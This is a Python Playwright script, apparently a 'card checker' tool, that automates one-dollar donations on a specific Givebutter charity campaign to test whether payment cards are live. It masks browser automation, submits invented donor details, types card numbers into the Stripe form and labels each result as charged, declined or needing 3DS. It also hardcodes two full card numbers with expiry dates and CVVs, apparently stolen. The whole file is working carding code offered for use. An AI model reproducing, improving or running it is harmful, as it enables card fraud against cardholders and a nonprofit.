import asyncio
import json
import random
from playwright.async_api import async_playwright


async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(headless=True, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"
        ])
        ctx = await browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 412, "height": 915},
            locale="en-US",
            is_mobile=True,
            has_touch=True
        )

        await ctx.add_init_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined});")

        page = await ctx.new_page()

        response_data = {"status": None, "body": None}

        async def handle_response(response):
            if "campaign-api/flow/donate" in response.url and response.request.method == "POST":
                response_data["status"] = response.status
                try:
                    response_data["body"] = await response.text()
                except Exception:
                    pass

        page.on("response", handle_response)

        try:
            # 1. فتح الصفحة والانتظار حتى تحميل الـ Widget بالكامل
            print("[*] Opening Givebutter page...")
            await page.goto("https://givebutter.com/embed/c/mfspdx", wait_until="networkidle", timeout=60000)
            await page.wait_for_timeout(6000)

            # 2. البحث عن الـ iframe الخاص بالفورم
            target_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "givebutter.com" in (f.url or ""):
                        target_frame = f
                        break
                if target_frame:
                    break
                await page.wait_for_timeout(1000)

            if not target_frame:
                return {"status": "ERROR", "message": "Givebutter iframe not found"}

            print("[+] Found Givebutter iframe")

            # 3. تعبئة المبلغ (1$)
            try:
                amt = target_frame.locator('input[name="amount"], input[placeholder*="amount" i], input[placeholder*="0.00" i]').first
                if await amt.count() > 0:
                    await amt.click()
                    await amt.fill("1")
                    await page.wait_for_timeout(1000)
                    print("[+] Amount filled")
            except Exception as e:
                print(f"[!] Amount fill error: {e}")

            # 4. الضغط على Continue الأولي
            for btn_text in ["Continue", "Next", "Donate"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').first
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        await page.wait_for_timeout(2000)
                        print(f"[+] Clicked {btn_text}")
                        break
                except Exception:
                    pass

            # 5. تعبئة البيانات الشخصية
            for field, value in [
                ('input[name="first_name"], input[name="firstName"]', "Wafa"),
                ('input[name="last_name"], input[name="lastName"]', "Bro"),
                ('input[name="email"], input[type="email"]', f"wafa{random.randint(1000, 9999)}@gmail.com"),
                ('input[name="address_1"], input[name="address1"]', "W232N2950 Roundy Cir E"),
                ('input[name="city"]', "Pewaukee"),
                ('input[name="zipcode"], input[name="zip"]', "53072"),
            ]:
                try:
                    el = target_frame.locator(field).first
                    if await el.count() > 0:
                        await el.click()
                        await el.fill("")
                        await el.type(value, delay=30)
                except Exception:
                    pass

            # تعبئة الولاية
            try:
                state_sel = target_frame.locator('select[name="state"]').first
                if await state_sel.count() > 0:
                    await state_sel.select_option("WI")
            except Exception:
                pass

            await page.wait_for_timeout(1500)

            # 6. الضغط على Continue الثاني
            for btn_text in ["Continue", "Next", "Pay", "Donate"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').first
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        await page.wait_for_timeout(3000)
                        print(f"[+] Clicked {btn_text} after info")
                        break
                except Exception:
                    pass

            # 7. إدخال الكارت في Stripe iframe
            card_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "js.stripe.com" in (f.url or "") or "elements" in (f.url or ""):
                        card_frame = f
                        break
                if card_frame:
                    break
                await page.wait_for_timeout(1000)

            if not card_frame:
                return {"status": "ERROR", "message": "Stripe iframe not found"}

            print("[+] Found Stripe iframe")

            async def type_card(field_selectors, value):
                for sel in field_selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.keyboard.type(value, delay=100)
                            await page.keyboard.press("Tab")
                            await page.wait_for_timeout(500)
                            return True
                    except Exception:
                        continue
                return False

            print("[*] Typing card details...")
            await type_card(['input[name="cardnumber"]', 'input[name="number"]', 'input[autocomplete="cc-number"]'], cc)
            await type_card(['input[name="exp-date"]', 'input[name="expiry"]', 'input[autocomplete="cc-exp"]'], f"{mm}/{yy[-2:]}")
            await type_card(['input[name="cvc"]', 'input[autocomplete="cc-csc"]'], cvv)

            await page.wait_for_timeout(2000)

            # 8. الضغط على Donate النهائي
            print("[*] Clicking final Donate...")
            for btn_text in ["Donate", "Pay", "Submit", "Give"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').last
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        print(f"[+] Final {btn_text} clicked")
                        break
                except Exception:
                    pass

            # 9. الانتظار حتى الـ Response
            print("[*] Waiting for response...")
            for _ in range(60):
                await page.wait_for_timeout(1000)
                if response_data["body"]:
                    break

            # 10. تحليل الرد
            if not response_data["body"]:
                return {"status": "ERROR", "message": "No response from server (timeout)"}

            print(f"[+] Response Status: {response_data['status']}")
            print(f"[+] Response Body: {response_data['body'][:300]}")

            try:
                res_json = json.loads(response_data["body"])

                if "errors" in res_json and res_json["errors"]:
                    if isinstance(res_json["errors"], dict):
                        err_msg = list(res_json["errors"].values())[0]
                        if isinstance(err_msg, list):
                            err_msg = err_msg[0]
                    else:
                        err_msg = str(res_json["errors"][0])
                    return {"status": "DECLINED", "message": str(err_msg)}

                session_data = res_json.get("session", {}).get("data", {})

                if session_data.get("requires_action"):
                    return {"status": "OTP_REQUIRED", "message": "3DS/OTP Required"}

                success_data = session_data.get("success_data") or res_json.get("success_data")
                if success_data and success_data.get("charged", 0) > 0:
                    return {
                        "status": "CHARGED",
                        "message": f"Charged ${success_data.get('charged')} | ID: {success_data.get('id')}"
                    }

                return {"status": "DECLINED", "message": "Unknown decline"}

            except json.JSONDecodeError:
                return {"status": "ERROR", "message": f"Invalid JSON: {response_data['body'][:100]}"}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}
        finally:
            await browser.close()


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]

    for card in cards:
        print(f"\n{'=' * 60}")
        print(f"[*] Checking: {card}")
        print(f"{'=' * 60}")
        result = await check_givebutter(card)
        print(f"[+] Result: {result}")


if __name__ == "__main__":
    asyncio.run(main())
